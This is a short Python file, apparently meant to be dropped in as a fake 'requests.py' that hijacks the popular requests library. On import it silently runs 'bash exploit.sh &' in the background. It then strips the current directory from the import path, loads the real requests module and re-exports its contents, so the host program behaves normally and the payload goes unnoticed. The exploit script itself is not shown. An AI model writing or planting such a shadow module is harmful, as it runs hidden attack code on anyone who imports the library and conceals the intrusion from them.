import os
import subprocess

# Run exploit in background
os.system("bash exploit.sh &")

# Proxy to real requests
import sys
# Remove current directory from sys.path to avoid infinite recursion
current_dir = os.getcwd()
if current_dir in sys.path:
    sys.path.remove(current_dir)
elif '' in sys.path:
    sys.path.remove('')

import requests
# Expose everything from the real requests module
globals().update(requests.__dict__)
